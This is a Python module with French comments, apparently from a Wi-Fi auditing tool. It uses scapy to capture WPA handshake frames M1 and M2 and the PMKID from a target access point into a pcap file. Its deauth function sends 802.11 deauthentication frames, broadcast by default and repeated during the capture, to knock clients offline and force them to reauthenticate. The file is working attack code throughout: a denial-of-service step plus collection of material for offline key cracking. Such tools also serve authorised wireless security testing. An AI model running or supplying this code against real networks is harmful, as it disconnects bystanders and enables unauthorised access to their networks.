"""
Capture ciblée : on récupère les deux premières trames du 4-way handshake (M1 et M2), et
le PMKID quand la box en propose un. Sans M1 ET M2 exploitables, le fichier .pcap ne sert
à rien — d'où le champ « valide » dans l'état renvoyé.

Quand la capture reste muette, une déauth force les clients à se réauthentifier : c'est
le seul moment où l'on émet, et c'est aussi ce qui rend la capture fiable en pratique.
"""

import time

import actions
from . import plateforme

try:
    from scapy.all import EAPOL, Dot11, Dot11Deauth, PcapWriter, RadioTap, sendp, sniff
    SCAPY = True
except ImportError:
    SCAPY = False

OUI_KDE = b"\x00\x0f\xac"


def _exiger_scapy():
    if not SCAPY:
        raise actions.ActionErreur("La capture a besoin de scapy : pip install -r requirements_wifi.txt")


def _infos_cle(brut):
    return int.from_bytes(brut[1:3], "big")


def _extraire_pmkid(brut):
    """Cherche le PMKID dans les données de clé (KDE OUI 00:0f:ac, type 4)."""
    try:
        donnees = brut[98:]
        i = 0
        while i + 6 <= len(donnees):
            if donnees[i] == 0xdd:
                longueur = donnees[i + 1]
                corps = donnees[i + 2:i + 2 + longueur]
                if corps[:3] == OUI_KDE and len(corps) >= 20 and corps[3] == 0x04:
                    return corps[4:20].hex()
                i += 2 + longueur
            else:
                i += 1
    except Exception:
        pass
    return None


def deauth(iface, bssid, client="ff:ff:ff:ff:ff:ff", nombre=8):
    """Déconnexion ciblée : quelques trames suffisent, inutile d'inonder pour une capture."""
    _exiger_scapy()
    paquet = (RadioTap()
              / Dot11(type=0, subtype=12, addr1=client, addr2=bssid, addr3=bssid)
              / Dot11Deauth(reason=7))
    sendp(paquet, iface=iface, count=nombre, inter=0.15, verbose=False)


def capturer(iface, bssid, chemin, client=None, delai=90, forcer=True):
    """Capture M1/M2 (+PMKID) dans un pcap. Renvoie un état structuré, jamais d'exception réseau."""
    _exiger_scapy()
    cible = bssid.lower()
    etat = {"m1": None, "m2": None, "pmkid": None}
    writer = PcapWriter(str(chemin), append=True, sync=True)
    debut = time.time()
    derniere_deauth = 0.0

    def traiter(paquet):
        nonlocal derniere_deauth
        if not paquet.haslayer(EAPOL):
            return
        entete = paquet[Dot11]
        if (entete.addr3 or "").lower() != cible:
            return
        brut = bytes(paquet[EAPOL])
        if len(brut) < 99:
            return
        infos = _infos_cle(brut)
        writer.write(paquet)

        if infos & 0x0080 and not infos & 0x0040:          # M2 : MIC présent, pas d'ACK
            etat["m2"] = etat["m2"] or entete.addr1
        elif infos & 0x0040 and not infos & 0x0080:        # M1 : ACK, pas de MIC
            etat["m1"] = etat["m1"] or entete.addr1
            pmkid = _extraire_pmkid(brut)
            if pmkid:
                etat["pmkid"] = pmkid

        if forcer and time.time() - derniere_deauth > 20:
            deauth(iface, bssid, client or "ff:ff:ff:ff:ff:ff")
            derniere_deauth = time.time()

    if forcer:
        deauth(iface, bssid, client or "ff:ff:ff:ff:ff:ff")

    try:
        while time.time() - debut < delai:
            sniff(iface=iface, prn=traiter, store=False, timeout=5)
            if etat["m1"] and etat["m2"] and (etat["pmkid"] or not forcer):
                break
    finally:
        writer.close()

    etat["valide"] = bool(etat["m1"] and etat["m2"])
    etat["duree"] = round(time.time() - debut, 1)
    etat["pcap"] = chemin.name
    return etat


def capturer_complet(iface, bssid, client=None, delai=90, forcer=True):
    """Passe la carte en moniteur, capture, puis remet la carte en service."""
    carte = plateforme.radio(iface)
    carte.mode_moniteur()
    try:
        chemin = plateforme.dossier_audits() / (bssid.replace(":", "") + ".pcap")
        return capturer(carte.interface_scapy(), bssid, chemin, client=client, delai=delai, forcer=forcer)
    finally:
        try:
            carte.mode_normal()
        except Exception:
            pass